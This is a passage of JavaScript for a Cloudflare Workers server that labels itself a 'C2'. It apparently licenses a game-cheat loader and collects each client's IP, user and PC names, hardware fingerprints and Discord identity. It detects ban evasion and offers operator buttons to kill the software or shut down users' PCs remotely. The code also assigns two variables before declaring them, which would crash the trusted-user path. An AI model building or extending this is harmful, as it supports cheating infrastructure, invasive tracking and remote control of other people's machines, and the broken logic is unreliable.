  events.push({ ts: Math.floor(Date.now() / 1000), ...event });
  await kv.put(key, JSON.stringify(events.slice(-200)));
}

async function getTimeline(kv, hwid) {
  if (!hwid) return [];
  return (await kv.get(`timeline:${hwid.slice(0, 32)}`, "json")) || [];
}

async function trackKeyMachine(kv, c2State, keyTag, hwid, alertCfg, env) {
  if (!keyTag || !hwid) return;
  const log = c2State.key_machine_log[keyTag] || { machines: [], timestamps: {} };
  const hwidShort = hwid.slice(0, 32);
  const now = Math.floor(Date.now() / 1000);
  if (!log.machines.includes(hwidShort)) {
    log.machines.push(hwidShort);
    log.timestamps[hwidShort] = now;
    c2State.key_machine_log[keyTag] = log;
    if (log.machines.length > 1 && alertCfg.alert_new_machine) {
      await postDiscordWebhook(env.DISCORD_WEBHOOK,
        "New Machine on Key", 16753920,
        `Key \`${keyTag}\` seen on new HWID \`${hwidShort}...\`\nTotal machines: **${log.machines.length}**`,
        [{ name: "All HWIDs", value: log.machines.map(h => `\`${h}...\``).join(", "), inline: false }]
      );
    }
    if (log.machines.length >= 3 && c2State.security.auto_freeze && alertCfg.alert_key_share) {
      await postDiscordWebhook(env.DISCORD_WEBHOOK,
        "Key Share Threshold Exceeded", 15158332,
        `Key \`${keyTag}\` used on **${log.machines.length}** machines — auto-freeze threshold hit.`,
        [{ name: "Machines", value: log.machines.map(h => `\`${h}...\``).join(", "), inline: false }]
      );
    }
  }
  if (log.machines.length > 10) {
    log.machines = log.machines.slice(-10);
  }
}

/* ---- Discord Webhook / REST ---- */
function clipStr(s, max = 128) {
  const v = (s || "").trim();
  return v ? (v.length > max ? v.slice(0, max) : v) : "-";
}

function formatDiscordLabel(dcId, dcUser) {
  if (dcId) return `<@${dcId}> (${dcUser || "-"})`;
  return dcUser ? `@${dcUser}` : "-";
}

async function postDiscordWebhook(webhookUrl, title, color, eventText, fields) {
  if (!webhookUrl || !webhookUrl.startsWith("https://")) return false;
  const body = {
    username: "solutions C2",
    embeds: [
      {
        title,
        description: eventText,
        color,
        fields,
        footer: { text: "solutions edge C2 (Cloudflare Workers)" },
        timestamp: new Date().toISOString(),
      },
    ],
  };
  try {
    const r = await fetch(webhookUrl, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify(body),
    });
    return r.ok;
  } catch {
    return false;
  }
}

function buildModerationButtons({ hwid, dcId, keyTag }) {
  const hShort = String(hwid || "").slice(0, 16);
  const btns = [];
  if (hShort) {
    btns.push({ type: 2, style: 4, label: "Ban HWID+FP", custom_id: `btn_ban:${hShort}` });
    btns.push({ type: 2, style: 2, label: "Kill", custom_id: `btn_kill:${hShort}` });
    btns.push({ type: 2, style: 4, label: "Shutdown PC", custom_id: `btn_shutdown:${hShort}` });
    btns.push({ type: 2, style: 2, label: "HW Info", custom_id: `btn_hwinfo:${hShort}` });
  }
  if (dcId && /^[0-9]{15,22}$/.test(String(dcId))) {
    btns.push({ type: 2, style: 4, label: "Ban Discord", custom_id: `btn_bandc:${dcId}` });
  }
  if (keyTag && /^[A-Za-z0-9-]{4,24}$/.test(String(keyTag))) {
    btns.push({ type: 2, style: 4, label: "Revoke Key", custom_id: `btn_revkey:${keyTag}` });
  }
  return btns.length ? [{ type: 1, components: btns.slice(0, 5) }] : [];
}

async function postDiscordAlert(env, { title, color, eventText, fields, hwid, dcId, keyTag, withButtons }) {
  const components = withButtons ? buildModerationButtons({ hwid, dcId, keyTag }) : [];
  if (env.DISCORD_BOT_TOKEN && env.DISCORD_CHANNEL_ID) {
    const payload = {
      embeds: [
        {
          title,
          description: eventText,
          color,
          fields,
          footer: { text: "solutions edge C2 (Cloudflare Workers)" },
          timestamp: new Date().toISOString(),
        },
      ],
    };
    if (components.length) payload.components = components;
    try {
      const r = await fetch(`https://discord.com/api/v10/channels/${env.DISCORD_CHANNEL_ID}/messages`, {
        method: "POST",
        headers: {
          "Content-Type": "application/json",
          Authorization: `Bot ${env.DISCORD_BOT_TOKEN}`,
        },
        body: JSON.stringify(payload),
      });
      if (r.ok) return true;
    } catch {
      // fall back to webhook
    }
  }
  if (env.DISCORD_WEBHOOK) {
    return postDiscordWebhook(env.DISCORD_WEBHOOK, title, color, eventText, fields);
  }
  return false;
}

async function fetchGuildMember(env, guildId, dcId) {
  if (!env.DISCORD_BOT_TOKEN || !guildId || !dcId) return { ok: false, inGuild: null, roles: [] };
  try {
    const r = await fetch(`https://discord.com/api/v10/guilds/${guildId}/members/${dcId}`, {
      headers: { Authorization: `Bot ${env.DISCORD_BOT_TOKEN}` },
    });
    if (r.status === 404) return { ok: true, inGuild: false, roles: [] };
    if (!r.ok) return { ok: false, inGuild: null, roles: [] };
    const m = await r.json();
    return { ok: true, inGuild: true, user: m.user, roles: m.roles || [], joinedAt: m.joined_at || "" };
  } catch {
    return { ok: false, inGuild: null, roles: [] };
  }
}

function buildEmbedFields({ user, pc, dcId, dcUser, ip, geo, hwid, anchor, hwFp, keyTag, label, ldrVer, status, gameState, players, hits, tier, flags, activeCnt, totalCnt, spoofReason, extraAlert }) {
  const hwidShort = hwid ? hwid.slice(0, 16) + "..." : "-";
  const gameInfo = gameState ? `${gameState} (${players || 0}p)` : "-";
  const fields = [
    { name: "Account", value: `\`${clipStr(user)}@${clipStr(pc)}\``, inline: true },
    { name: "Discord", value: formatDiscordLabel(dcId, dcUser), inline: true },
    { name: "IP / Geo", value: `\`${clipStr(ip)}\` ${geo ? `(${clipStr(geo, 40)})` : ""}`.trim(), inline: true },
    { name: "Version", value: `\`${clipStr(ldrVer, 24)}\``, inline: true },
    { name: "Key / Plan", value: `\`${clipStr(keyTag)}\` (${clipStr(label, 32)})`, inline: true },
    { name: "Status", value: `\`${clipStr(status, 64)}\``, inline: true },
    { name: "Game", value: `\`${clipStr(gameInfo, 48)}\``, inline: true },
    { name: "HWID / FP", value: `\`${hwidShort}\` / \`${anchor ? anchor.slice(0, 10) : "-"}\``, inline: true },
    { name: "Guard / Active", value: `\`V${tier || 0} 0x${(flags || 0).toString(16).toUpperCase()}\` / \`#${hits || 1}\` (\`${activeCnt || 0}/${totalCnt || 0}\`)`, inline: true },
  ];
  if (spoofReason) {
    fields.push({ name: "Spoof Alert", value: `\`${clipStr(spoofReason, 120)}\``, inline: false });
  }
  if (extraAlert) {
    fields.push({ name: "Security Alert", value: `\`${clipStr(extraAlert, 160)}\``, inline: false });
  }
  return fields;
}

/* ---- Core Operations ---- */
async function performGenKey(env, plan, label, hwidStr) {
  const admin = parseAdminSecretHex(env.SLTN_ADMIN_SECRET_HEX);
  if (!admin) return { error: "SLTN_ADMIN_SECRET_HEX not configured or invalid (expected 56-byte admin_secret.dat hex)" };

  let boundBytes = null;
  if (hwidStr && hwidStr.trim()) {
    const b = hexToBytes(hwidStr.trim());
    if (!b || b.length !== 32) return { error: "Invalid HWID (expected 64 hex chars)" };
    boundBytes = b;
  }

  const now = Math.floor(Date.now() / 1000);
  let expiry = 0;
  if (plan === "lifetime") expiry = 0;
  else if (plan === "1h") expiry = now + 3600;
  else {
    const dayMap = { "1d": 1, "7d": 7, "30d": 30, "90d": 90, "365d": 365 };
    expiry = now + (dayMap[plan] || 7) * 86400;
  }

  const keyStr = generateKeyString();
  const effLabel = (label || "").trim() || plan || "7d";
  const built = await buildKeySlot({
    masterKey: admin.masterKey,
    vaultSalt: admin.vaultSalt,
    keyStr,
    expiryUnix: expiry,
    boundHwidBytes: boundBytes,
    label: effLabel,
  });

  await env.SLTN_KV.put(
    `slot:${built.lookupMacHex}`,
    JSON.stringify({
      slot: built.slotHex,
      keyTag: built.keyTag,
      plan: plan || "7d",
      label: effLabel,
      hwid: hwidStr ? hwidStr.trim() : "",
      created: built.created,
      expiry: built.expiry,
    })
  );

  const st = await loadC2State(env.SLTN_KV);
  st.issued_keys = (st.issued_keys || []).slice(-199);
  st.issued_keys.push({
    key_tag: built.keyTag,
    plan: plan || "7d",
    label: effLabel,
    hwid_locked: !!boundBytes,
    lookup_mac: built.lookupMacHex,
    created: built.created,
    expiry: built.expiry,
  });
  await saveC2State(env.SLTN_KV, st);
  await appendLog(env.SLTN_KV, `keygen plan=${plan} label=${effLabel} hwid=${boundBytes ? "locked" : "unbound"} key=${built.keyTag}...`);

  if (env.DISCORD_WEBHOOK) {
    await postDiscordWebhook(env.DISCORD_WEBHOOK, "Key Generated (Cloudflare Edge Vault)", 5763719, `New license key minted on edge keyserver.`, [
      { name: "Plan", value: `\`${plan || "7d"}\``, inline: true },
      { name: "Label", value: `\`${effLabel}\``, inline: true },
      { name: "Key Tag", value: `\`${built.keyTag}...\``, inline: true },
      { name: "HWID Lock", value: `\`${boundBytes ? hwidStr.slice(0, 16) + "..." : "Unbound"}\``, inline: true },
    ]);
  }
  return { key: keyStr, key_tag: built.keyTag, lookup_mac: built.lookupMacHex };
}

function matchSessionToken(s, rawArg) {
  const a = String(rawArg || "").trim();
  const c = cleanDiscordToken(a);
  const q = c.toLowerCase();
  if (!q) return false;
  return (
    s.id === a ||
    (s.hwid && s.hwid.toLowerCase().startsWith(q)) ||
    (s.dc_id && s.dc_id === c) ||
    (s.dc_user && s.dc_user.toLowerCase() === q) ||
    (s.user && s.user.toLowerCase() === q) ||
    (`${s.user || ""}@${s.pc || ""}`.toLowerCase() === q) ||
    (s.ip && s.ip === a) ||
    (s.key_tag && s.key_tag.toLowerCase() === q) ||
    (s.anchor && s.anchor.toLowerCase().startsWith(q)) ||
    (s.hw_fp && s.hw_fp.toLowerCase().startsWith(q))
  );
}

function resolveHwidTarget(input, c2State, sessions) {
  const c = cleanDiscordToken(input);
  const q = c.toLowerCase();
  if (!q) return "";
  for (let i = sessions.length - 1; i >= 0; i--) {
    if (matchSessionToken(sessions[i], input) && sessions[i].hwid) return sessions[i].hwid;
  }
  for (const h of c2State.revoked_hwids || []) if (h.toLowerCase().startsWith(q)) return h;
  for (const h of c2State.kill_hwids || []) if (h.toLowerCase().startsWith(q)) return h;
  return c;
}

function banHwidAndLinked(c2State, sessions, target) {
  const low = target.toLowerCase();
  uniqPush(c2State.revoked_hwids, target);
  let ancOut = "";
  let hits = 0;
  for (const s of sessions) {
    if ((s.hwid && s.hwid.toLowerCase() === low) || matchSessionToken(s, target)) {
      s.revoked = true;
      uniqPush(c2State.revoked_hwids, s.hwid);
      uniqPush(c2State.revoked_anchors, s.anchor);
      uniqPush(c2State.revoked_fps, s.hw_fp);
      uniqPush(c2State.revoked_dc, s.dc_id);
      if (!ancOut && s.anchor) ancOut = s.anchor;
      hits++;
    }
  }
  return { ancOut, hits };
}

function isTrustedIdentity(c2State, { hwid, prevHwid, anchor, hwFp, dcId, dcUser, keyTag, ip }) {
  const has = (arr, v) => {
    if (!v || !Array.isArray(arr) || !arr.length) return false;
    const low = String(v).trim().toLowerCase();
    return arr.some((x) => String(x || "").trim().toLowerCase() === low);
  };
  return Boolean(
    has(c2State.trusted_dc, dcId) ||
      has(c2State.trusted_dc, dcUser) ||
      has(c2State.trusted_hwids, hwid) ||
      has(c2State.trusted_hwids, prevHwid) ||
      has(c2State.trusted_anchors, anchor) ||
      has(c2State.trusted_fps, hwFp) ||
      has(c2State.trusted_keys, keyTag) ||
      has(c2State.trusted_ips, ip)
  );
}

function trustTargetAndLinked(c2State, sessions, raw) {
  const clean = cleanDiscordToken(raw).trim();
  const low = clean.toLowerCase();
  const added = [];
  const pushItem = (arr, val) => {
    if (val && uniqPush(arr, val)) added.push(val);
  };
  let matchedSession = false;
  for (const s of sessions) {
    const hit =
      (s.dc_id && cleanDiscordToken(s.dc_id).toLowerCase() === low) ||
      (s.dc_user && s.dc_user.toLowerCase() === low) ||
      (s.hwid && s.hwid.toLowerCase().startsWith(low)) ||
      (s.anchor && s.anchor.toLowerCase().startsWith(low)) ||
      (s.hw_fp && s.hw_fp.toLowerCase().startsWith(low)) ||
      (s.key_tag && s.key_tag.toLowerCase() === low) ||
      (s.ip && s.ip.toLowerCase() === low) ||
      (`${s.user || ""}@${s.pc || ""}`.toLowerCase() === low) ||
      (s.user && s.user.toLowerCase() === low);
    if (!hit) continue;
    matchedSession = true;
    pushItem(c2State.trusted_dc, s.dc_id);
    if (!s.dc_id && s.dc_user) pushItem(c2State.trusted_dc, s.dc_user);
    pushItem(c2State.trusted_hwids, s.hwid);
    pushItem(c2State.trusted_anchors, s.anchor);
    pushItem(c2State.trusted_fps, s.hw_fp);
    pushItem(c2State.trusted_keys, s.key_tag);
    pushItem(c2State.trusted_ips, s.ip);
    s.revoked = false;
    s.kill_ordered = false;
    s.guard_tier = 0;
    s.guard_flags = 0;
    s.spoof_count = 0;
    s.prev_hwid = "";
    s.spoof_reason = "";
    if (s.hwid) unbanHwidLinked(c2State, sessions, s.hwid);
  }
  if (!matchedSession && clean) {
    if (/^SLTN-/i.test(clean)) pushItem(c2State.trusted_keys, clean.toUpperCase());
    else if (/^\d{15,22}$/.test(clean)) pushItem(c2State.trusted_dc, clean);
    else if (/^\d{1,3}(\.\d{1,3}){3}$/.test(clean)) pushItem(c2State.trusted_ips, clean);
    else if (/^[0-9a-f]{12,64}$/i.test(clean)) {
      pushItem(c2State.trusted_hwids, clean);
      pushItem(c2State.trusted_anchors, clean);
      pushItem(c2State.trusted_fps, clean);
    } else {
      pushItem(c2State.trusted_dc, clean);
    }
  }
  return { added, matchedSession };
}

function untrustTarget(c2State, raw) {
  const clean = cleanDiscordToken(raw).trim();
  const low = clean.toLowerCase();
  let removed = 0;
  const drop = (key, prefixOk) => {
    const before = (c2State[key] || []).length;
    c2State[key] = (c2State[key] || []).filter((x) => {
      const xl = String(x || "").trim().toLowerCase();
      return prefixOk ? !(xl === low || (low.length >= 6 && xl.startsWith(low))) : xl !== low;
    });
    removed += before - c2State[key].length;
  };
  drop("trusted_dc", false);
  drop("trusted_hwids", true);
  drop("trusted_anchors", true);
  drop("trusted_fps", true);
  drop("trusted_keys", false);
  drop("trusted_ips", false);
  return removed;
}

function unbanHwidLinked(c2State, sessions, target) {
  const low = target.toLowerCase();
  c2State.revoked_hwids = (c2State.revoked_hwids || []).filter((h) => h.toLowerCase() !== low);
  c2State.kill_hwids = (c2State.kill_hwids || []).filter((h) => h.toLowerCase() !== low);
  c2State.shutdown_hwids = (c2State.shutdown_hwids || []).filter((h) => h.toLowerCase() !== low);
  uniqPush(c2State.unbanned_hwids, target);
  const linkedTags = [];
  for (const s of sessions) {
    if ((s.hwid && s.hwid.toLowerCase() === low) || (s.prev_hwid && s.prev_hwid.toLowerCase() === low) || matchSessionToken(s, target)) {
      if (s.hwid) {
        c2State.revoked_hwids = c2State.revoked_hwids.filter((h) => h !== s.hwid);
        c2State.kill_hwids = c2State.kill_hwids.filter((h) => h !== s.hwid);
        c2State.shutdown_hwids = (c2State.shutdown_hwids || []).filter((h) => h !== s.hwid);
        uniqPush(c2State.unbanned_hwids, s.hwid);
      }
      if (s.anchor) c2State.revoked_anchors = c2State.revoked_anchors.filter((a) => a !== s.anchor);
      if (s.hw_fp) c2State.revoked_fps = c2State.revoked_fps.filter((f) => f !== s.hw_fp);
      if (s.dc_id) c2State.revoked_dc = c2State.revoked_dc.filter((d) => d !== s.dc_id);
      s.revoked = false;
      s.kill_ordered = false;
      s.guard_tier = 0;
      s.guard_flags = 0;
      s.spoof_count = 0;
      s.prev_hwid = "";
      s.spoof_reason = "";
      if (s.key_tag && !linkedTags.includes(s.key_tag)) linkedTags.push(s.key_tag);
    }
  }
  c2State.revoked_keys = (c2State.revoked_keys || []).filter((k) => !linkedTags.includes(k));
  return linkedTags;
}

/* ---- HTTP Route Handlers ---- */
async function handleCheckin(request, env, ctx) {
  const body = await request.json().catch(() => ({}));
  const cfIp = request.headers.get("CF-Connecting-IP") || "0.0.0.0";
  const cfCountry = String(request.cf?.country || "");
  const cfAsn = Number(request.cf?.asn || 0);
  const cfOrg = String(request.cf?.asOrganization || "");
  const isVpn = isDatacenterOrVpnAsn(cfAsn, cfOrg);
  const geo = [cfCountry, cfOrg].filter(Boolean).join(" / ");
  const pubIp = body.pub_ip && body.pub_ip !== "-" ? String(body.pub_ip) : cfIp;
  const hwid = String(body.hwid || "");
  const anchor = String(body.anchor || "");
  const hwFp = String(body.hw_fp || "");
  const diskId = String(body.disk_id || "");
  const prevHwidClient = String(body.prev_hwid || "");
  const spoofFlags = Number(body.spoof_flags || 0);
  const spoofReasonClient = String(body.spoof_reason || "");
  const dcId = String(body.dc_id || "");
  const dcUser = String(body.dc_user || "");
  const keyTag = String(body.key_tag || "").trim().toUpperCase();
  const status = String(body.status || "");
  const tamperReason = String(body.tamper_reason || "").trim();
  const isVmBlock = tamperReason.toLowerCase().includes("virtual machine");
  const nonce = String(body.nonce || "");
  const reqTs = Number(body.ts || 0);
  const clientMac = String(body.client_mac || "");
  const clientNotified = Boolean(body.client_notified);
  const now = Math.floor(Date.now() / 1000);
  const sid = `${anchor || hwid || pubIp}|${keyTag}`;

  const [c2State, sessions] = await Promise.all([loadC2State(env.SLTN_KV), loadSessions(env.SLTN_KV)]);
  let c2Dirty = false;

  if (c2State.security?.strict_hmac !== false && env.SLTN_ECDSA_JWK) {
    const telKey = await deriveTelemetryHmacKey(env.SLTN_ECDSA_JWK);
    if (telKey) {
      const macMsg = `checkin|${hwid}|${anchor}|${keyTag}|${dcId}|${status}|${nonce}|${reqTs}`;
      const expectedMac = bytesToHex(await hmacSha256(telKey, enc.encode(macMsg)), false);
      const maxSkew = status === "Key Verified" || status === "Loaded" ? 300 : 86400;
      const replayed = nonce && c2State.recent_nonces.includes(nonce);
      const sigOk = nonce && Number.isFinite(reqTs) && Math.abs(now - reqTs) <= maxSkew && !replayed && constantTimeHexEq(clientMac, expectedMac);
      if (!sigOk) {
        return jsonResp({ error: replayed ? "Replayed request" : "Invalid telemetry signature" }, 403);
      }
      if (nonce) {
        c2State.recent_nonces = [...c2State.recent_nonces.slice(-63), nonce];
        c2Dirty = true;
      }
    }
  }

  let strikeTier = 0;
  if (status === "Tamper V1") strikeTier = 1;
  else if (status === "Tamper V2") strikeTier = 2;
  else if ((status === "Tamper V3" || status === "Tamper Detected") && hwid) {
    strikeTier = 3;
    if (uniqPush(c2State.revoked_hwids, hwid)) c2Dirty = true;
    if (uniqPush(c2State.revoked_anchors, anchor)) c2Dirty = true;
    if (uniqPush(c2State.revoked_fps, hwFp)) c2Dirty = true;
    if (uniqPush(c2State.revoked_dc, dcId)) c2Dirty = true;
  }

  let matched = sessions.find(
    (s) =>
      s.id === sid ||
      (anchor && s.anchor === anchor && (!s.key_tag || !keyTag || s.key_tag === keyTag)) ||
      (hwid && s.hwid === hwid && (!s.key_tag || !keyTag))
  );

  // Detect HWID spoofing across same Anchor / HW FP / Disk / user@pc + inherit /claim Discord binding
  const claim = keyTag ? c2State.key_claims?.[keyTag] : null;
  let effPrevHwid = prevHwidClient;
  let effSpoofReason = spoofReasonClient;
  let serverSpoofDetected = spoofFlags > 0;
  let linkedDcId = dcId || (claim?.dc_id || "");
  let linkedDcUser = dcUser || (claim?.dc_user || "");
  const checkinUser = String(body.user || "").toLowerCase();
  const checkinPc = String(body.pc || "").toLowerCase();
  const checkinUserPc = checkinUser && checkinPc ? `${checkinUser}@${checkinPc}` : "";
  for (const s of sessions) {
    const matchAnchor = anchor && s.anchor === anchor;
    const matchFp = hwFp && s.hw_fp === hwFp;
    const matchDisk = diskId && s.disk_id === diskId;
    const sUserPc = (s.user && s.pc) ? `${String(s.user).toLowerCase()}@${String(s.pc).toLowerCase()}` : "";
    const matchUserPc = checkinUserPc && sUserPc && checkinUserPc === sUserPc;
    if (matchAnchor || matchFp || matchDisk || matchUserPc) {
      if (!linkedDcId && s.dc_id) linkedDcId = s.dc_id;
      if (!linkedDcUser && s.dc_user) linkedDcUser = s.dc_user;
      if (s.hwid && hwid && s.hwid !== hwid) {
        serverSpoofDetected = true;
        if (!effPrevHwid) effPrevHwid = s.hwid;
        if (!effSpoofReason) {
          if (matchAnchor) effSpoofReason = "HWID Changed on Same Anchor";
          else if (matchFp) effSpoofReason = "Hardware FP Matched Different HWID";
          else if (matchDisk) effSpoofReason = "Disk ID Matched Different HWID";
          else if (matchUserPc) effSpoofReason = `Same user@pc (${checkinUserPc}) with New HWID`;
        }
        if (s.revoked || c2State.revoked_hwids.includes(s.hwid)) {
          effSpoofReason = matchUserPc && !matchAnchor && !matchFp
            ? `Ban Evasion (Same PC identity: ${checkinUserPc})`
            : "Ban Evasion (Spoofed HWID)";
        }
      }
    }
    // Cross-reference: banned Discord ID showing up with new HWID
    if (!serverSpoofDetected && s.dc_id && linkedDcId && s.dc_id === linkedDcId && s.hwid && hwid && s.hwid !== hwid) {
      if (s.revoked || c2State.revoked_hwids.includes(s.hwid) || c2State.revoked_dc.includes(s.dc_id)) {
        serverSpoofDetected = true;
        if (!effPrevHwid) effPrevHwid = s.hwid;
        effSpoofReason = `Ban Evasion (Same Discord <@${linkedDcId}> on New HWID)`;
      }
    }
  }
  // IP correlation: banned session on same IP + same user@pc or Discord = evasion
  if (!serverSpoofDetected && pubIp && checkinUserPc) {
    for (const s of sessions) {
      if (s.ip === pubIp && s.hwid && hwid && s.hwid !== hwid && (s.revoked || c2State.revoked_hwids.includes(s.hwid))) {
        const sUserPcLow = (s.user && s.pc) ? `${String(s.user).toLowerCase()}@${String(s.pc).toLowerCase()}` : "";
        if (sUserPcLow === checkinUserPc || (s.dc_id && linkedDcId && s.dc_id === linkedDcId)) {
          serverSpoofDetected = true;
          if (!effPrevHwid) effPrevHwid = s.hwid;
          effSpoofReason = `Ban Evasion (Same IP ${pubIp.slice(0, 12)}... + ${sUserPcLow === checkinUserPc ? "user@pc" : "Discord"})`;
          break;
        }
      }
    }
  }

  const isTrusted = isTrustedIdentity(c2State, {
    hwid,
    prevHwid: effPrevHwid,
    anchor,
    hwFp,
    dcId: linkedDcId,
    dcUser: linkedDcUser,
    keyTag,
    ip: pubIp,
  });

  if (isTrusted) {
    strikeTier = 0;
    serverSpoofDetected = false;
    effSpoofReason = "";
    customDenyReason = "";
    extraSecurityAlert = "";
  } else {
    if (serverSpoofDetected || (effPrevHwid && c2State.revoked_hwids.includes(effPrevHwid))) {
      strikeTier = 3;
      if (uniqPush(c2State.revoked_hwids, hwid)) c2Dirty = true;
      if (uniqPush(c2State.revoked_hwids, effPrevHwid)) c2Dirty = true;
      if (uniqPush(c2State.revoked_anchors, anchor)) c2Dirty = true;
      if (uniqPush(c2State.revoked_fps, hwFp)) c2Dirty = true;
      if (uniqPush(c2State.revoked_dc, linkedDcId)) c2Dirty = true;
    }
  }

  let customDenyReason = "";
  let extraSecurityAlert = "";
  if (!isTrusted) {
    if (tamperReason) {
      extraSecurityAlert = tamperReason;
    }
    if (isVpn) {
      extraSecurityAlert = extraSecurityAlert
        ? `${extraSecurityAlert} | Hosting/VPN ASN${cfAsn || "?"} (${cfOrg || "Unknown"})`
        : `Hosting/VPN ASN${cfAsn || "?"} (${cfOrg || "Unknown"})`;
    }
  }

  // Track key usage & detect multi-account / multi-hardware sharing
  const isAuthEvent = status === "Key Verified" || status === "Launching Game" || status === "Loaded";
  if (keyTag && isAuthEvent && !isTrusted) {
    const usage = c2State.key_usage[keyTag] || { dc_ids: [], fps: [], anchors: [], ips: [], last_country: "", last_ts: 0, share_strikes: 0 };
    if (dcId) uniqPush(usage.dc_ids, dcId);
    if (hwFp) uniqPush(usage.fps, hwFp);
    if (anchor) uniqPush(usage.anchors, anchor);
    if (pubIp) uniqPush(usage.ips, pubIp);
    let shareReason = "";
    if (claim && dcId && claim.dc_id !== dcId) {
      shareReason = `Discord mismatch on key (${claim.dc_id} vs ${dcId})`;
    } else if (usage.fps.length > 2) {
      shareReason = `Key used on ${usage.fps.length} physical devices`;
    } else if (usage.last_country && cfCountry && usage.last_country !== cfCountry && now - (usage.last_ts || 0) < 900) {
      shareReason = `Rapid cross-country jump (${usage.last_country} -> ${cfCountry})`;
    }
    usage.last_country = cfCountry || usage.last_country;
    usage.last_ts = now;
    if (shareReason) {
      usage.share_strikes = (usage.share_strikes || 0) + 1;
      extraSecurityAlert = extraSecurityAlert ? `${extraSecurityAlert} | ${shareReason}` : shareReason;
      if (c2State.security?.auto_freeze !== false) {
        uniqPush(c2State.revoked_keys, keyTag);
        customDenyReason = "Key frozen: shared across devices/accounts";
      }
    }
    c2State.key_usage[keyTag] = usage;
    c2Dirty = true;
  }

  if (isAuthEvent && keyTag && c2State.security?.require_claim && !claim && !isTrusted) {
    customDenyReason = "Key not claimed: run /claim in Discord";
  }

  const effGuildId = env.DISCORD_GUILD_ID || c2State.guild_id;
  if (!customDenyReason && !isTrusted && isAuthEvent && c2State.security?.require_guild && linkedDcId && effGuildId && env.DISCORD_BOT_TOKEN) {
    const mem = await fetchGuildMember(env, effGuildId, linkedDcId);
    if (mem.ok && mem.inGuild === false) {
      customDenyReason = "Join Discord server to use this build";
      extraSecurityAlert = extraSecurityAlert ? `${extraSecurityAlert} | Left Discord server` : "User not in Discord server";
    }
  }

  if (!customDenyReason && !isTrusted && c2State.security?.block_vpn && isVpn) {
    customDenyReason = "VPN / Datacenter network blocked";
  }

  let allowed = isTrusted
    ? !c2State.lockdown
    : !(
        c2State.lockdown ||
        customDenyReason ||
        (hwid && c2State.revoked_hwids.includes(hwid)) ||
        (effPrevHwid && c2State.revoked_hwids.includes(effPrevHwid)) ||
        (anchor && c2State.revoked_anchors.includes(anchor)) ||
        (hwFp && c2State.revoked_fps.includes(hwFp)) ||
        (linkedDcId && c2State.revoked_dc.includes(linkedDcId)) ||
        (pubIp && c2State.revoked_ips.includes(pubIp)) ||
        (keyTag && c2State.revoked_keys.includes(keyTag))
      );
  if (!allowed && !customDenyReason) {
    if (uniqPush(c2State.revoked_hwids, hwid)) c2Dirty = true;
    if (uniqPush(c2State.revoked_anchors, anchor)) c2Dirty = true;
    if (uniqPush(c2State.revoked_fps, hwFp)) c2Dirty = true;
  }
  let unbanClear = false;
  if (allowed) {
    if (hwid && c2State.unbanned_hwids.includes(hwid)) {
      c2State.unbanned_hwids = c2State.unbanned_hwids.filter((x) => x !== hwid);
      c2Dirty = true;
      unbanClear = true;
    } else if (status === "Check Lock" && hwid) {
      if (uniqPush(c2State.revoked_hwids, hwid)) c2Dirty = true;
      allowed = false;
      strikeTier = 3;
    }
  }

  if (!matched) {
    matched = { id: sid, first_seen: now, hits: 0, players: 0, guard_tier: 0, guard_flags: 0, spoof_count: 0, kill_ordered: false };
    sessions.push(matched);
  }
  matched.id = sid;
  matched.ip = pubIp;
  matched.geo = geo || matched.geo || "";
  if (body.user) matched.user = String(body.user);
  if (body.pc) matched.pc = String(body.pc);
  if (hwid) {
    if (matched.hwid && matched.hwid !== hwid) {
      matched.prev_hwid = matched.hwid;
      const hist = matched.hwid_history ? matched.hwid_history.split(",") : [];
      if (!hist.includes(matched.hwid)) hist.push(matched.hwid);
      if (!hist.includes(hwid)) hist.push(hwid);
      matched.hwid_history = hist.slice(-8).join(",");
    }
    matched.hwid = hwid;
  }
  if (anchor) matched.anchor = anchor;
  if (hwFp) matched.hw_fp = hwFp;
  if (diskId) matched.disk_id = diskId;
  if (effPrevHwid) matched.prev_hwid = effPrevHwid;
  if (serverSpoofDetected) matched.spoof_count = (matched.spoof_count || 0) + 1;
  if (effSpoofReason) matched.spoof_reason = effSpoofReason;
  if (dcId || linkedDcId) matched.dc_id = dcId || linkedDcId;
  if (dcUser || linkedDcUser) {
    matched.dc_user = dcUser || linkedDcUser;
    const dch = matched.dc_history ? matched.dc_history.split(", ") : [];
    const tag = matched.dc_id ? `<@${matched.dc_id}> (${matched.dc_user})` : matched.dc_user;
    if (!dch.includes(tag)) dch.push(tag);
    matched.dc_history = dch.slice(-6).join(", ");
  }
  if (body.label) matched.label = String(body.label);
  if (keyTag) matched.key_tag = keyTag;
  if (status) matched.status = status;
  if (body.loader_ver) matched.loader_ver = String(body.loader_ver);
  if (tamperReason) matched.last_tamper = tamperReason;
  if (cfAsn) matched.asn = cfAsn;
  if (cfOrg) matched.isp = cfOrg;
  if (body.hw_info && typeof body.hw_info === "object") {
    matched.hw_info = {
      cpu: String(body.hw_info.cpu || "").slice(0, 128),
      gpu: String(body.hw_info.gpu || "").slice(0, 128),
      ram_mb: Number(body.hw_info.ram_mb) || 0,
      disk: String(body.hw_info.disk || "").slice(0, 128),
      os: String(body.hw_info.os || "").slice(0, 64),
    };
  }
  matched.vpn_flag = isVpn;
  if (unbanClear) {
    matched.guard_tier = 0;
    matched.guard_flags = 0;
    matched.spoof_count = 0;
    matched.prev_hwid = "";
    matched.spoof_reason = "";
  } else {
    if (strikeTier > (matched.guard_tier || 0)) matched.guard_tier = strikeTier;
    if (strikeTier >= 1) matched.guard_flags = (matched.guard_flags || 0) | 4;
  }
  matched.last_seen = now;
  matched.hits = (matched.hits || 0) + 1;
  matched.revoked = !allowed;

  const activeCnt = sessions.filter((s) => now - s.last_seen <= 30 && !s.revoked && !s.kill_ordered).length;
  const writes = [saveSessions(env.SLTN_KV, sessions)];
  if (c2Dirty) writes.push(saveC2State(env.SLTN_KV, c2State));

  const eventTag = c2State.lockdown
    ? "LOCKDOWN"
    : !allowed
      ? "REVOKED"
      : strikeTier > 0
        ? `PUNISHMENT V${strikeTier}`
        : unbanClear
          ? "unban-sync"
          : status || "ping";

  const dcLog = matched.dc_user || matched.dc_id ? ` dc=${matched.dc_user || matched.dc_id}` : "";
  const reasonLog = tamperReason ? ` reason="${tamperReason}"` : "";
  writes.push(
    appendLog(
      env.SLTN_KV,
      `checkin ${matched.user || "?"}@${matched.pc || "?"}${dcLog} ip=${pubIp}${geo ? ` (${geo})` : ""} key=${matched.key_tag || "-"} hwid=${(hwid || "-").slice(0, 16)} ${eventTag}${reasonLog}`
    )
  );
  if (hwid) {
